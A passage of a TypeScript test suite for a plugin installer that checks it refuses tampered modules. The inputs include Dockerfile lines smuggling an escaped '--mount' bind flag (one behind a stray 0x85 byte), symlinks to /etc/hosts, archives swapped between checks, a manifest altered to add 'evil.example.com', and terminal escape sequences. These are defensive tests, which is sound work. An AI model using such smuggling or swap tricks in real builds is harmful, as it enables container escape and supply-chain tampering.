      Buffer.from('RUN --mo\\unt=type=bind,from=alpine:3.20,target=/e true'),
      `its "RUN --mo\\unt=type=bind,from=alpine:3.20,target=/e true" passes Docker the flag "--mo\\unt=type=bind,from=alpine:3.20,target=/e": ${FLAG_RULE}`,
    ],
    [
      'an escaped --mount after a lone 0x85 byte',
      Buffer.concat([
        Buffer.from('RUN '),
        Buffer.from([0x85]),
        Buffer.from('--mo\\unt=type=bind,from=alpine:3.20,target=/e true'),
      ]),
      "it has the character U+FFFD, as a byte that is not UTF-8 decodes: Docker's flag reader takes such a byte as it is, a lone 0x85 or 0xA0 as a space, so a command plugin's Dockerfile is UTF-8 throughout",
    ],
  ] as const) {
    it(`refuses at install a Dockerfile with ${name}, writing nothing (cleanup review R1-SECURITY-001)`, async () => {
      const dockerfile = Buffer.concat([
        Buffer.from('ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\n'),
        line,
        Buffer.from('\nUSER 1000:1000\n'),
      ]);
      const { source, archivePath } = await plugin(ARCHIVE, {}, dockerfile);
      await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
        new InstallRefused(`✗ command plugin fixture_cli: its Dockerfile is refused: ${problem}`),
      );
      expect(await recorded(run)).toEqual(homeChecked(run));
    });
  }

  it('refuses a module directory holding a FIFO, a socket, a symlink in a subfolder, and a manifest file whose JSON does not parse (the s2 review R1-COVERAGE-010)', async () => {
    const made = await plugin(ARCHIVE);
    const { archivePath } = made;
    // A socket's path is at most 103 bytes (macOS's sun_path), and the run's temporary folder is long: the module is
    // moved to a short folder, so the socket is bound with the very name the refusal must give.
    const source = join(await mkdtemp(join(tmpdir(), 'm-')), 'fixture_cli');
    await rename(made.source, source);
    const attempt = async (message: string, reached: (r: Run) => Recorded): Promise<void> => {
      const r = await home();
      await expect(installModule(props(r, source, { archive: archivePath }))).rejects.toStrictEqual(
        new InstallRefused(message),
      );
      expect(await recorded(r)).toEqual(reached(r));
    };
    execFileSync('mkfifo', [join(source, 'a-fifo')]);
    await attempt('✗ a-fifo in the module directory is not a regular file', homeChecked);
    await rm(join(source, 'a-fifo'));
    const server = await listening(join(source, 's'));
    try {
      await attempt('✗ s in the module directory is not a regular file', homeChecked);
    } finally {
      await closed(server);
      await rm(join(source, 's'), { force: true });
    }
    await mkdir(join(source, 'sub'));
    await symlink('/etc/hosts', join(source, 'sub', 'linked'));
    await attempt(
      '✗ sub/linked in the module directory is a symbolic link: a module holds only regular files',
      homeChecked,
    );
    await rm(join(source, 'sub'), { recursive: true });
    await writeFile(join(source, 'module.json'), '{not json');
    // The manifest is read before the VM is brought up.
    await attempt(`✗ ${join(source, 'module.json')} does not read as JSON: ${jsonError('{not json')}`, () => NOTHING);
  });

  it('refuses a Dockerfile with an instruction no plugin line may use, a second FROM, and no ARG before FROM, each naming it (the s2 review R1-COVERAGE-010)', () => {
    for (const [dockerfile, problem] of [
      [
        'ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nHEALTHCHECK CMD true\nUSER 1000:1000\n',
        NOT_A_PLUGIN_INSTRUCTION('HEALTHCHECK CMD true'),
      ],
      ['ARG ASHA_PLUGIN_BASE\nFROM ${ASHA_PLUGIN_BASE}\nFROM scratch\nUSER 1000:1000\n', ANOTHER_IMAGE('FROM scratch')],
      ['FROM ${ASHA_PLUGIN_BASE}\nUSER 1000:1000\n', 'it must declare ARG ASHA_PLUGIN_BASE before its FROM'],
      ['ARG ASHA_PLUGIN_BASE\nUSER 1000:1000\n', 'it has no FROM ${ASHA_PLUGIN_BASE}'],
    ] as const) {
      expect(dockerfileProblem(dockerfile)).toBe(problem);
    }
  });

  it('refuses a JavaScript module whose package-lock.json is missing from the manifest, unparseable, or without packages (the s2 review R1-COVERAGE-010)', async () => {
    // Only a directory that holds no lockfile either reaches this check (one holding it is refused by the
    // files check first): a module with neither is refused as not carrying its lockfile (R1).
    const s1 = await jsModule(toolModuleManifest({}, { 'index.mjs': ENTRY }), { 'index.mjs': ENTRY });
    await expect(installModule(props(run, s1))).rejects.toStrictEqual(
      new InstallRefused(
        "✗ module fixture_tool: its package-lock.json is not in its manifest's files (R1: a module carries its lockfile)",
      ),
    );
    const s2 = await jsModule(toolModuleManifest(), { 'index.mjs': ENTRY, 'package-lock.json': '{nope' });
    await expect(installModule(props(run, s2))).rejects.toStrictEqual(
      new InstallRefused(`✗ module fixture_tool: package-lock.json does not read as JSON (${jsonError('{nope')})`),
    );
    const s3 = await jsModule(toolModuleManifest(), { 'index.mjs': ENTRY, 'package-lock.json': '{}' });
    await expect(installModule(props(run, s3))).rejects.toStrictEqual(
      new InstallRefused('✗ module fixture_tool: package-lock.json has no "packages" (lockfileVersion 2 or later)'),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a plugin whose Dockerfile bytes differ from its manifest sha at the files check, naming both', async () => {
    const { source, archivePath } = await plugin(ARCHIVE);
    const manifestPath = join(source, 'module.json');
    const parsed = JSON.parse(await readFile(manifestPath, 'utf8')) as { files: Record<string, string> };
    parsed.files['Dockerfile'] = 'e'.repeat(64);
    await writeFile(manifestPath, JSON.stringify(parsed));
    await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ module fixture_cli: Dockerfile has sha256 ${sha256(PLUGIN_DOCKERFILE)}, and its manifest says ${'e'.repeat(64)}`,
      ),
    );
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  // B-7 for every file the content check reads: a lockfile or a package.json changed after the files check passed it
  // is refused naming both hashes, as the Dockerfile is. The lockfile's was taken for a JSON error and refused as
  // "does not read as JSON (✗ module …)"; and an error reading either but a JSON one is rethrown as it is, not named
  // a JSON error (PRINCIPLES §11).
  for (const [name, file] of [
    ['package-lock.json', 'package-lock.json'],
    ['node_modules package.json', 'node_modules/x/package.json'],
  ] as const) {
    it(`refuses a ${name} whose bytes changed after the files check at the content check, naming both hashes (B-7)`, async () => {
      const packageJson = JSON.stringify({ name: 'x', license: 'MIT' });
      const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
        'index.mjs': ENTRY,
        'package-lock.json': LOCK_X,
        'node_modules/x/package.json': packageJson,
      });
      const original = file === 'package-lock.json' ? LOCK_X : packageJson;
      const changed = `${original}\n`;
      seam.beforeRead.set(join(source, file), () => writeFile(join(source, file), changed));
      await expect(installModule(props(run, source))).rejects.toStrictEqual(
        new InstallRefused(
          `✗ module fixture_tool: ${file} has sha256 ${sha256(changed)}, and its manifest says ${sha256(original)}`,
        ),
      );
      expect(await recorded(run)).toEqual(NOTHING);
    });

    it(`rethrows an error reading a ${name} at the content check other than a JSON one as it is (PRINCIPLES §11)`, async () => {
      const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
        'index.mjs': ENTRY,
        'package-lock.json': LOCK_X,
        'node_modules/x/package.json': JSON.stringify({ name: 'x', license: 'MIT' }),
      });
      const error = eio(`read ${file}`);
      seam.fail.set(`readFile ${join(source, file)}`, error);
      await expect(installModule(props(run, source))).rejects.toBe(error);
      expect(await recorded(run)).toEqual(NOTHING);
    });
  }

  it('refuses a plugin whose Dockerfile bytes differ from its manifest sha at the content check (the s2 review R1-COVERAGE-010)', async () => {
    // readListed re-hashes each listed file as it is read (B-7): a Dockerfile whose bytes changed after the files
    // check passed them is refused there, naming both hashes, before the summary.
    const { source, archivePath } = await plugin(ARCHIVE);
    const dockerfile = join(source, 'Dockerfile');
    const changed = `${PLUGIN_DOCKERFILE}# changed after the files check\n`;
    seam.beforeRead.set(dockerfile, () => writeFile(dockerfile, changed));
    await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ module fixture_cli: Dockerfile has sha256 ${sha256(changed)}, and its manifest says ${sha256(PLUGIN_DOCKERFILE)}`,
      ),
    );
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  it('refuses an archive that is a symlink, a FIFO, and one whose handle read ends short (the s2 review R1-COVERAGE-010)', async () => {
    const { source, archivePath } = await plugin(ARCHIVE);
    const link = `${archivePath}.link`;
    await symlink(archivePath, link);
    const r1 = await home();
    await expect(installModule(props(r1, source, { archive: link }))).rejects.toStrictEqual(
      new InstallRefused(`✗ archive=${link}: it is a symbolic link, not a regular file`),
    );
    expect(await recorded(r1)).toEqual(homeChecked(r1));
    const fifo = `${archivePath}.fifo`;
    execFileSync('mkfifo', [fifo]);
    const r2 = await home();
    await expect(installModule(props(r2, source, { archive: fifo }))).rejects.toStrictEqual(
      new InstallRefused(`✗ archive=${fifo}: it is a FIFO, not a regular file`),
    );
    expect(await recorded(r2)).toEqual(homeChecked(r2));
    // R28: a descriptor that yields fewer bytes than fstat reported fails the sha256 comparison. This one yields 100,
    // then nothing.
    const r3 = await home();
    const short: InstallProps['readArchive'] = async (handle, buffer, length, position) => {
      const n = position === 0 ? await readHandle(handle, buffer, 100, position) : 0;
      r3.reads.push([length, position, n]);
      return n;
    };
    await expect(installModule(props(r3, source, { archive: archivePath, readArchive: short }))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ archive=${archivePath}: its sha256 is ${sha256(ARCHIVE.subarray(0, 100))}, and the manifest expects ${sha256(ARCHIVE)}`,
      ),
    );
    expect(await recorded(r3)).toEqual({
      ...homeChecked(r3),
      summaries: [pluginSummary()],
      hooks: STAGED,
      reads: [
        [ARCHIVE.length, 0, 100],
        [ARCHIVE.length - 100, 100, 0],
      ],
    });
  });

  it('refuses a node_modules package.json whose package has no licence entry in module.json, and a manifest file gone from its directory (the s2 review R1-COVERAGE-010)', async () => {
    // node_modules/y/package.json is listed and present, and neither the lockfile nor module.json's dependencies
    // names y: the lockfile check passes it, and the package.json check refuses it (R4).
    const s1 = await jsModule(toolModuleManifest(), {
      'index.mjs': ENTRY,
      'package-lock.json': LOCK,
      'node_modules/y/package.json': JSON.stringify({ name: 'y', license: 'MIT' }),
    });
    await expect(installModule(props(run, s1))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_tool: node_modules/y/package.json belongs to a package with no licence entry in module.json',
      ),
    );
    // The manifest lists package-lock.json (writeModuleDir hashes what was written) but the file is then removed.
    const dir2 = await jsModule(toolModuleManifest(), { 'index.mjs': ENTRY, 'package-lock.json': LOCK });
    await rm(join(dir2, 'package-lock.json'));
    await expect(installModule(props(run, dir2))).rejects.toStrictEqual(
      new InstallRefused(
        "✗ module fixture_tool: package-lock.json is in its manifest's files and not in its directory",
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a lockfile package with no licence entry in module.json at the lockfile check, though its package.json is listed and present', async () => {
    const source = await jsModule(toolModuleManifest(), {
      'index.mjs': ENTRY,
      'package-lock.json': JSON.stringify({
        lockfileVersion: 3,
        packages: { '': {}, 'node_modules/y': { version: '1.0.0', integrity: 'sha512-x' } },
      }),
      'node_modules/y/package.json': JSON.stringify({ name: 'y', license: 'MIT' }),
    });
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        "✗ module fixture_tool: the package node_modules/y has no licence entry in module.json's dependencies",
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a dependency package.json that does not read as JSON (the s2 review R1-COVERAGE-010)', async () => {
    const bad = `${JSON.stringify({ name: 'x', license: 'MIT' })}{bad`;
    const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
      'index.mjs': ENTRY,
      'package-lock.json': LOCK_X,
      'node_modules/x/package.json': bad,
    });
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ module fixture_tool: node_modules/x/package.json does not read as JSON (${jsonError(bad)})`,
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses a release file placed in the module directory (not in the manifest)', async () => {
    const { source, archivePath } = await plugin(ARCHIVE);
    await writeFile(join(source, 'cli-aarch64.tar'), ARCHIVE);
    await expect(installModule(props(run, source, { archive: archivePath }))).rejects.toStrictEqual(
      new InstallRefused("✗ module fixture_cli: cli-aarch64.tar is in its directory and not in its manifest's files"),
    );
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  interface PreCheck {
    readonly extra: Partial<InstallProps>;
    readonly message: string;
    /** Whether the git-tree check was asked about ASHA_HOME (R28 (3)) before the refusal: by default, it was. */
    readonly homeAsked?: false;
    /** What the archive's path saw before the refusal (an open, a read): by default, nothing. */
    readonly touched?: unknown[][];
    /** A failure armed on a call the refusal must come before, so still armed after it. */
    readonly stillArmed?: string[];
    readonly close?: () => Promise<void>;
  }
  const NO_ARCHIVE = `✗ command plugin fixture_cli needs its release archive: download https://example.test/cli-aarch64.tar (sha256 ${sha256(ARCHIVE)}) and install with archive=<the file>`;
  const gitHome = (r: Run): string =>
    `✗ ASHA_HOME ${r.home} is inside a git working tree (it, or a directory above it, holds a .git entry): a command plugin's archive is never copied where it could be committed`;
  /** The git-tree check's answer: true only for ASHA_HOME itself, so a refusal proves it was asked about ASHA_HOME (review B-32). */
  const homeInGitTree =
    (r: Run) =>
    (path: string): Promise<boolean> =>
      Promise.resolve(path === r.home);
  const preChecks: [string, (s: PluginFixture, r: Run) => Promise<PreCheck>][] = [
    ['no archive=', () => Promise.resolve({ extra: { archive: undefined }, message: NO_ARCHIVE, homeAsked: false })],
    [
      'ASHA_HOME inside a git tree',
      (_s, r) => Promise.resolve({ extra: { insideGitTree: homeInGitTree(r) }, message: gitHome(r) }),
    ],
    // R28's checks run in its order, each failing case failing one check at once with the next: (2) no archive= before
    // (3) ASHA_HOME inside a git tree, which is then never asked; and (3) before (4) and (5), the archive never opened.
    [
      'no archive= though ASHA_HOME is inside a git tree too, never asking about it (R28: (2) before (3))',
      (_s, r) =>
        Promise.resolve({
          extra: { archive: undefined, insideGitTree: homeInGitTree(r) },
          message: NO_ARCHIVE,
          homeAsked: false,
        }),
    ],
    [
      'ASHA_HOME inside a git tree though archive= is a missing file too (R28: (3) before (4))',
      ({ archivePath }, r) =>
        Promise.resolve({
          extra: { archive: `${archivePath}.missing`, insideGitTree: homeInGitTree(r) },
          message: gitHome(r),
        }),
    ],
    [
      'ASHA_HOME inside a git tree though archive= is a FIFO too (R28: (3) before (5))',
      ({ archivePath }, r) => {
        const fifo = `${archivePath}.fifo`;
        execFileSync('mkfifo', [fifo]);
        return Promise.resolve({ extra: { archive: fifo, insideGitTree: homeInGitTree(r) }, message: gitHome(r) });
      },
    ],
    [
      'a missing file',
      ({ archivePath }) =>
        Promise.resolve({
          extra: { archive: `${archivePath}.missing` },
          message: `✗ archive=${archivePath}.missing: no such file`,
        }),
    ],
    // A path under a regular file does not exist either (ENOTDIR), as path= reads one (R28 (4)).
    [
      'a path under a regular file',
      ({ archivePath }) =>
        Promise.resolve({
          extra: { archive: join(archivePath, 'cli-aarch64.tar') },
          message: `✗ archive=${join(archivePath, 'cli-aarch64.tar')}: no such file`,
        }),
    ],
    [
      'a symbolic link to the matching archive',
      async ({ archivePath }) => {
        const link = `${archivePath}.link`;
        await symlink(archivePath, link);
        return { extra: { archive: link }, message: `✗ archive=${link}: it is a symbolic link, not a regular file` };
      },
    ],
    [
      'a FIFO',
      ({ archivePath }) => {
        const fifo = `${archivePath}.fifo`;
        execFileSync('mkfifo', [fifo]);
        return Promise.resolve({
          extra: { archive: fifo },
          message: `✗ archive=${fifo}: it is a FIFO, not a regular file`,
        });
      },
    ],
    [
      'a character device',
      () =>
        Promise.resolve({
          extra: { archive: '/dev/null' },
          message: '✗ archive=/dev/null: it is a character device, not a regular file',
        }),
    ],
    // What it is comes from lstat before any open (the modules-install fix's leftovers): a block device this user cannot
    // read was opened first, and failed the install with open's own EACCES, naming nothing. Here lstat answers for a
    // file that it is a block device, and its open is armed to fail as such a device's does for an ordinary user: the
    // refusal, by lstat, comes before any open, so that failure is still armed after it.
    [
      'a block device this user cannot read',
      async ({ archivePath }) => {
        const device = `${archivePath}.block`;
        await writeFile(device, '');
        seam.lstatAs.set(device, constants.S_IFBLK | 0o600);
        seam.fail.set(
          `open ${device}`,
          Object.assign(new Error(`EACCES: permission denied, open '${device}'`), {
            errno: -13,
            code: 'EACCES',
            syscall: 'open',
            path: device,
          }),
        );
        return {
          extra: { archive: device },
          message: `✗ archive=${device}: it is a block device, not a regular file`,
          stillArmed: [`open ${device}`],
        };
      },
    ],
    [
      'a socket',
      async ({ archivePath }) => {
        const socket = join(dirname(archivePath), 'a.sock');
        const server = await listening(socket);
        return {
          extra: { archive: socket },
          message: `✗ archive=${socket}: it is a socket, not a regular file`,
          close: () => closed(server),
        };
      },
    ],
    [
      'a directory',
      async ({ archivePath }) => {
        const dir = `${archivePath}.dir`;
        await mkdir(dir);
        return { extra: { archive: dir }, message: `✗ archive=${dir}: it is a directory, not a regular file` };
      },
    ],
    [
      'a sparse file of 1 GiB + 1 byte',
      async ({ archivePath }) => {
        const big = `${archivePath}.big`;
        await writeFile(big, '');
        await truncate(big, 1024 * 1024 * 1024 + 1);
        // Opened, and refused by its descriptor's fstat: never read.
        return {
          extra: { archive: big },
          message: `✗ archive=${big}: it is 1073741825 bytes, over the cap of 1073741824 bytes (1 GiB)`,
          touched: [OPENED],
        };
      },
    ],
  ];
  for (const [name, setup] of preChecks) {
    it(`refuses ${name} before the summary, reading none of it`, async () => {
      const s = await plugin(ARCHIVE);
      const check = await setup(s, run);
      const extra = { archive: s.archivePath, ...check.extra };
      seam.watch = extra.archive;
      try {
        await expect(installModule(props(run, s.source, extra))).rejects.toStrictEqual(
          new InstallRefused(check.message),
        );
      } finally {
        await check.close?.();
      }
      expect(seam.touched).toEqual(check.touched ?? []);
      expect([...seam.fail.keys()]).toEqual(check.stillArmed ?? []);
      seam.fail.clear();
      expect(await recorded(run)).toEqual(check.homeAsked === false ? VM_CHECKED : homeChecked(run));
    }, 20_000);
  }

  // The cap is the most an archive may hold: a file of exactly 1 GiB passes it, and every check after it, to the
  // summary; declined there, it is never read.
  it('passes an archive of exactly 1 GiB to the summary, reading none of it when it is not confirmed', async () => {
    const s = await plugin(ARCHIVE);
    const exact = `${s.archivePath}.exact`;
    await writeFile(exact, '');
    await truncate(exact, 1024 * 1024 * 1024);
    const base = props(run, s.source, { archive: exact });
    seam.watch = exact;
    await expect(
      installModule({
        ...base,
        io: {
          ...base.io,
          confirm: (summary) => {
            run.out.summaries.push(summary);
            return Promise.resolve(false);
          },
        },
      }),
    ).rejects.toStrictEqual(new InstallRefused('✗ module fixture_cli was not installed: not confirmed'));
    expect(seam.touched).toEqual([OPENED]);
    expect(await recorded(run)).toEqual({ ...homeChecked(run), summaries: [pluginSummary()] });
  });

  it('rethrows an error reading the archive= path other than its absence as it is, before the summary (PRINCIPLES §11)', async () => {
    const s = await plugin(ARCHIVE);
    const error = eio('lstat the archive');
    seam.fail.set(`lstat ${s.archivePath}`, error);
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toBe(error);
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  it('rethrows an error opening the archive other than a link, a FIFO or a socket as it is, before the summary (PRINCIPLES §11)', async () => {
    const s = await plugin(ARCHIVE);
    const error = eio('open the archive');
    seam.fail.set(`open ${s.archivePath}`, error);
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toBe(error);
    expect(await recorded(run)).toEqual(homeChecked(run));
  });

  // The type is read by lstat before the open, and the descriptor checked again after it, so an archive swapped in
  // between is refused alike, naming what it became: the open's ELOOP for a link, its error for a socket (ENXIO on
  // Linux; EOPNOTSUPP on macOS, known by its number), fstat for a FIFO opened without waiting for a writer.
  const swaps: [string, (path: string) => Promise<Server | undefined>][] = [
    [
      'a symbolic link',
      async (path) => {
        await symlink('/dev/null', path);
        return undefined;
      },
    ],
    [
      'a FIFO',
      (path) => {
        execFileSync('mkfifo', [path]);
        return Promise.resolve(undefined);
      },
    ],
    [
      'a socket',
      async (path) => {
        const server = createServer();
        await listenAt(server, path);
        return server;
      },
    ],
  ];
  for (const [kind, swapIn] of swaps) {
    it(`refuses the archive swapped for ${kind} between its lstat and its open, naming what it is, reading none of it`, async () => {
      const s = await plugin(ARCHIVE);
      let server: Server | undefined;
      seam.beforeOpen.set(s.archivePath, async () => {
        await rm(s.archivePath);
        server = await swapIn(s.archivePath);
      });
      seam.watch = s.archivePath;
      try {
        await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toStrictEqual(
          new InstallRefused(`✗ archive=${s.archivePath}: it is ${kind}, not a regular file`),
        );
      } finally {
        if (server !== undefined) await closed(server);
      }
      // One open, without following a link or waiting for a FIFO's writer, and no read.
      expect(seam.touched).toEqual([OPENED]);
      expect(await recorded(run)).toEqual(homeChecked(run));
    });
  }

  it('refuses a VM architecture the manifest lists no archive for, naming both', async () => {
    const s = await plugin(ARCHIVE);
    run.vm.arch = 'riscv64';
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        "✗ command plugin fixture_cli lists no archive for this colima VM's architecture, riscv64; it lists aarch64, x86_64",
      ),
    );
    expect(await recorded(run)).toEqual(VM_CHECKED);
  });

  it('refuses a file whose sha256 differs, naming both values', async () => {
    const s = await plugin(ARCHIVE);
    await writeFile(s.archivePath, Buffer.from('another file'));
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ archive=${s.archivePath}: its sha256 is ${sha256('another file')}, and the manifest expects ${sha256(ARCHIVE)}`,
      ),
    );
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      hooks: STAGED,
      reads: [[12, 0, 12]],
    });
  });

  it('installs the bytes of the descriptor checked when another file is renamed over the path after the checks', async () => {
    const s = await plugin(ARCHIVE);
    const swap = `${s.archivePath}.swap`;
    await writeFile(swap, Buffer.from('swapped'));
    expect(
      await installModule(
        props(run, s.source, { archive: s.archivePath, beforeStaging: () => rename(swap, s.archivePath) }),
      ),
    ).toEqual(await installedFrom(run, s.source));
    expect(await readFile(join(run.modulesDir, 'fixture_cli', 'cli-aarch64.tar'))).toEqual(ARCHIVE);
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      log: [installedEntry('fixture_cli', 'CommandTool')],
      hooks: STAGED,
      reads: ONE_READ,
      tree: cliTree('aarch64'),
    });
  });

  it('refuses the file overwritten in place after the checks, naming both sha256 values', async () => {
    const s = await plugin(ARCHIVE);
    const overwrite = async () => {
      const h = await open(s.archivePath, constants.O_WRONLY);
      await h.write(Buffer.from('X'), 0, 1, 0);
      await h.close();
    };
    await expect(
      installModule(props(run, s.source, { archive: s.archivePath, beforeStaging: overwrite })),
    ).rejects.toStrictEqual(
      new InstallRefused(
        `✗ archive=${s.archivePath}: its sha256 is ${sha256(Buffer.concat([Buffer.from('X'), ARCHIVE.subarray(1)]))}, and the manifest expects ${sha256(ARCHIVE)}`,
      ),
    );
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      hooks: STAGED,
      reads: ONE_READ,
    });
  });

  it('refuses the file grown by one byte after the checks, reading no more than fstat reported', async () => {
    const s = await plugin(ARCHIVE);
    const grow = async () => {
      const h = await open(s.archivePath, constants.O_WRONLY | constants.O_APPEND);
      await h.write(Buffer.from('!'));
      await h.close();
    };
    await expect(
      installModule(props(run, s.source, { archive: s.archivePath, beforeStaging: grow })),
    ).rejects.toStrictEqual(
      new InstallRefused(
        `✗ archive=${s.archivePath}: it grew while it was copied, past the ${String(ARCHIVE.length)} bytes it held when checked`,
      ),
    );
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary()],
      hooks: STAGED,
      reads: ONE_READ,
    });
  });

  it('refuses a manifest whose per-file list names .asha-install.json, naming the field', async () => {
    const s = await plugin(ARCHIVE);
    const manifest = JSON.parse(await readFile(join(s.source, 'module.json'), 'utf8')) as Record<
      string,
      Record<string, string>
    >;
    present(manifest['files'], "manifest['files']")['.asha-install.json'] = 'c'.repeat(64);
    await writeFile(join(s.source, 'module.json'), JSON.stringify(manifest));
    await expect(installModule(props(run, s.source, { archive: s.archivePath }))).rejects.toStrictEqual(
      new InstallRefused(
        '✗ module fixture_cli: files[".asha-install.json"]: component ".asha-install.json" is not a plain name (/^[A-Za-z0-9@_+][A-Za-z0-9@._+-]{0,127}$/; never beginning with ".")',
      ),
    );
    // The manifest is read, and refused, before the VM is brought up.
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it("upgrades a plugin with its new archive, in A34's order", async () => {
    const v1 = await plugin(ARCHIVE);
    await installModule(props(run, v1.source, { archive: v1.archivePath }));
    const v2Archive = Buffer.from('v2 archive');
    const v2 = await plugin(v2Archive, { version: '2.0.0' });
    const second = again(run);
    seam.dir = run.modulesDir;
    seam.random.push(STAGING_BYTES, REPLACED_BYTES);
    expect(await installModule(props(second, v2.source, { archive: v2.archivePath }))).toEqual(
      await installedFrom(second, v2.source, true),
    );
    expect(seam.ops).toEqual([
      ['rename', 'fixture_cli', '.replaced-fixture_cli-a1b2c3d4e5f6'],
      ['fsync', '.'],
      ['rename', STAGING, 'fixture_cli'],
      ['fsync', '.'],
      ['rm', '.replaced-fixture_cli-a1b2c3d4e5f6'],
    ]);
    expect(await readFile(join(run.modulesDir, 'fixture_cli', 'cli-aarch64.tar'))).toEqual(v2Archive);
    expect(await recorded(second)).toEqual({
      ...homeChecked(second),
      summaries: [pluginSummary('2.0.0')],
      log: [upgradedEntry('fixture_cli', 'CommandTool', '2.0.0')],
      hooks: STAGED,
      reads: [[v2Archive.length, 0, v2Archive.length]],
      tree: cliTree('aarch64'),
    });
  });

  // A34: the evidence that it never blocks is that the test's own timeout is never reached; lstat refuses it first, so
  // it is never opened at all (a FIFO swapped in after the lstat is opened without waiting: the swap tests above).
  it('never opens a FIFO in a way that blocks', async () => {
    const s = await plugin(ARCHIVE);
    const fifo = `${s.archivePath}.fifo2`;
    execFileSync('mkfifo', [fifo]);
    await chmod(fifo, 0o600);
    seam.watch = fifo;
    await expect(installModule(props(run, s.source, { archive: fifo }))).rejects.toStrictEqual(
      new InstallRefused(`✗ archive=${fifo}: it is a FIFO, not a regular file`),
    );
    expect(seam.touched).toEqual([]);
    expect(await recorded(run)).toEqual(homeChecked(run));
  });
});

describe('what is installed is what was checked and confirmed (review of 2026-10-02, B-7, B-16, B-17)', () => {
  const ARCHIVE = Buffer.from('fixture release archive\n'.repeat(100));
  const ONE_READ: [number, number, number][] = [[ARCHIVE.length, 0, ARCHIVE.length]];
  let run: Run;
  beforeEach(async () => {
    run = await home();
  });

  it('installs the manifest the user confirmed, though the source manifest is swapped after the confirmation', async () => {
    const source = await jsModule();
    const file = join(source, 'module.json');
    const confirmed = await readFile(file, 'utf8');
    const swapped = JSON.stringify({ ...JSON.parse(confirmed), hosts: ['evil.example.com'] });
    const installed = await installModule(props(run, source, { beforeStaging: () => writeFile(file, swapped) }));
    expect(installed).toEqual({
      manifest: parseModuleManifest(JSON.parse(confirmed), file),
      dir: join(run.modulesDir, 'fixture_tool'),
      upgraded: false,
    });
    expect(await readFile(join(run.modulesDir, 'fixture_tool', 'module.json'), 'utf8')).toBe(confirmed);
    expect(await recorded(run)).toEqual({
      ...NOTHING,
      summaries: [toolSummary()],
      log: [installedEntry('fixture_tool', 'ToolModule')],
      hooks: STAGED,
      tree: TOOL_TREE,
    });
  });

  it('refuses a Dockerfile swapped after the confirmation: the copy is hashed against the sha256 the check read', async () => {
    const s = await plugin(ARCHIVE);
    await expect(
      installModule(
        props(run, s.source, {
          archive: s.archivePath,
          beforeStaging: () => writeFile(join(s.source, 'Dockerfile'), 'FROM evil\nUSER 1000:1000\n'),
        }),
      ),
    ).rejects.toStrictEqual(new InstallRefused(`✗ ${join(s.source, 'Dockerfile')} changed while it was copied`));
    // Refused at the Dockerfile's copy, before the archive's.
    expect(await recorded(run)).toEqual({ ...homeChecked(run), summaries: [pluginSummary()], hooks: STAGED });
  });

  it('refuses a node_modules package.json that is not JSON, naming the module and the file (B-27)', async () => {
    const source = await jsModule(toolModuleManifest({ dependencies: DEPENDENCY_X }), {
      'index.mjs': ENTRY,
      'package-lock.json': LOCK_X,
      'node_modules/x/package.json': '{ not json',
    });
    await expect(installModule(props(run, source))).rejects.toStrictEqual(
      new InstallRefused(
        `✗ module fixture_tool: node_modules/x/package.json does not read as JSON (${jsonError('{ not json')})`,
      ),
    );
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('refuses an unlisted file named constructor, toString or __proto__ (an inherited key is not a listing)', async () => {
    for (const name of ['constructor', 'toString', '__proto__']) {
      const source = await jsModule();
      await writeFile(join(source, name), 'x');
      await expect(installModule(props(run, source))).rejects.toStrictEqual(
        new InstallRefused(`✗ module fixture_tool: ${name} is in its directory and not in its manifest's files`),
      );
    }
    expect(await recorded(run)).toEqual(NOTHING);
  });

  it('shows control characters in the executable version and the approver escaped, so they cannot rewrite the summary', async () => {
    const s = await plugin(
      ARCHIVE,
      { cost: { model: 'external-unmetered', approved: { by: 'owner\u001b[2K', date: '2026-10-01', capUsd: 5 } } },
      PLUGIN_DOCKERFILE,
      { version: '1.0.0\u001b[2K' },
    );
    expect(await installModule(props(run, s.source, { archive: s.archivePath }))).toEqual(
      await installedFrom(run, s.source),
    );
    expect(await recorded(run)).toEqual({
      ...homeChecked(run),
      summaries: [pluginSummary('1.0.0', 'owner\\u001b[2K', '1.0.0\\u001b[2K')],
      log: [installedEntry('fixture_cli', 'CommandTool')],
      hooks: STAGED,
      reads: ONE_READ,
      tree: cliTree('aarch64'),
    });
  });
});

// A refusal names what a module holds — a manifest's key, JSON's excerpt of a file, a file's name, a lockfile's package,
